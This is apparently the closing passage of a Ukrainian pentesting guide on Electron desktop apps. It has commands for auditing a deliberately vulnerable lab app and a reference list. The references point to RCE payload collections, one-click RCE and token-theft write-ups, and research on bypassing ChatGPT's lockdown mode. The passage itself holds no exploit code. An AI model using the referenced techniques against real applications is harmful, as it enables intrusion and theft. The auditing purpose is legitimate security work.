# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Колишня опублікована адреса для наявних закладок: [настільні застосунки Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Маршрут усієї сторінки перенаправляє сюди; історичний фрагмент не підтримується.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Фішинг і викрадення облікових даних у застосунках Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Читання довільних файлів у настільному застосунку Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: зловживання відсутністю ізоляції контексту — CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Майстер-клас із злому сучасних настільних застосунків за допомогою XSS і RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking — добірка ресурсів про (не)безпеку Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Неправильне використання API Electron: перший вибір зловмисника](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Корисні навантаження RCE для nodeIntegration в Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE в застосунках Electron одним клацанням](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Небезпека shell.openExternal() в Electron — численні шляхи до віддаленого виконання коду](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Дозволяйте довільні URL-адреси — очікуйте довільного виконання коду](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Досягнення RCE у відомому японському чат-інструменті за допомогою застарілої функції Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop — віддалене виконання коду](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code — віддалене виконання коду в обмеженому режимі (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Викрадення токена GitHub одним клацанням через ін’єкцію подій клавіатури у вебперегляді VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Проблема VS Code #319593: вебперегляди можуть запускати довільні комбінації клавіш в основному робочому середовищі](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code #319705: підтверджувати відкриття ноутбука й не приймати контекст installExtension, наданий викликачем](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code #319813: блокувати програмне повторне надсилання натискань клавіш і клацань у вебпереглядах ноутбуків](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / розширення локального робочого середовища](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 — MarkDoom: як я зламав усі основні IDE за 2 тижні](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: злам популярних настільних застосунків і виявлення нової поверхні атаки в Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Безпека Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences для BrowserWindow в Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: зворотна розробка будь-чого](https://github.com/morluto/rea)
- [24] [Відновлення артефактів JavaScript за допомогою REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Робочі процеси JavaScript-застосунків між рівнями за допомогою REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research — обхід режиму блокування ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
